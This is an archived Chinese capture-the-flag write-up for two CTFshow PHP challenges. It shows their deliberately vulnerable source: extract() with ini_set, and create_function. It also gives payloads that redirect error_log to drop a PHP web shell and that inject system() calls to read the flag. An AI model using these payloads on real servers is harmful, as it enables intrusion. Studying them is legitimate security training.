---
title: CTFSHOW红包题目
author: Chu0
blog_name: 初零·b10g
blog_url: https://bowuchuling.github.io/
source_url: https://bowuchuling.github.io/posts/1824e02a.html
published_at: '2023-08-13'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- WP
summary: ctfshow，狠狠掐小米！
license: 版权归原作者所有
content_hash: sha256:b8ae5624541723295ce7e9466885723b160592917d54744fa169e9283c42565b
---

> **原文标题**：CTFSHOW红包题目
> **作者 / 博客**：Chu0（[初零·b10g](https://bowuchuling.github.io/)）
> **原文链接**：<https://bowuchuling.github.io/posts/1824e02a.html>
> **发布日期**：2023-08-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 红包7

题目源码

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2023-08-08 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2023-08-08 00:26:48
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

highlight_file(__FILE__);
error_reporting(2);

extract($_GET);
ini_set($name,$value);

system(
    "ls '".filter($_GET[1])."'"
);

function filter($cmd){
    $cmd = str_replace("'","",$cmd);
    $cmd = str_replace("\\","",$cmd);
    $cmd = str_replace("`","",$cmd);
    $cmd = str_replace("$","",$cmd);
    return $cmd;
}
```

这里是第一次见到了extract函数，百度之后知道了是一个赋值函数，主要用于变量覆盖方面

![image-20230813202700381](./images/01.webp)

大致意思就是

```fortran
我们传入:
?name=value
结果为：
$name=value
给name进行了一波赋值
```

ini_set()函数可以对php.ini进行配置，看了wp之后知道这题是需要更改报错日志路径进而写入恶意命令

```php
payload1：
?name=error_log&value=/var/www/html/1.php&1=%00<?php system("cat /f*");?>
这里还用到了一个技巧，系统命令可以使用%00进行截断，进而触发报错，而报错会把所有的报错信息全部写入报错日志当中，而我们可以通过ini_set修改报错日志的储存路径，进而实现了恶意命令的写入。类似于包含日志。
payload2：
?name=error_log&value=/var/www/html/2.php&1=%00<?php system("echo 'PD9waHAgZXZhbCgkX1BPU1RbJ2NtZCddKTsgPz4=' | base64 -d > /var/www/html/chu1.php"); ?>
```

## 红包8

**源代码**

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2023-08-08 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2023-08-08 00:26:48
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

highlight_file(__FILE__);
error_reporting(0);

extract($_GET);
create_function($name,base64_encode($value))();
```

这道题目主要考察的是create_function()的做法，之前接触过两个相关题目，不过都是在第二个参数上做文章，多次测试之后发现由于base64编码的限制似乎无计可施，尝试所有该编码函数的漏洞，没查到。最后一招，摇人。得到了payload，后续网上搜得到了以下博客：<https://blog.csdn.net/soldi_er/article/details/116244642?csdn_share_tail=%7B%22type%22%3A%22blog%22%2C%22rType%22%3A%22article%22%2C%22rId%22%3A%22116244642%22%2C%22source%22%3A%22m0_74044466%22%7D&fromshare=blogdetail>

这里是在第一个参数上做文章，举例

```nsis
create_function("$a=123","return 1;")

该函数处理之后将会得到以下匿名函数

name1($a=123){
return 1;
}

这里我们就可以在第一个参数的位置进行闭合
name=$name=123){}phpinfo();/*
这个时候就可以执行任意php代码啦
?name=$name=123){}system("cat /f*");/*&value=1
得到flag
```
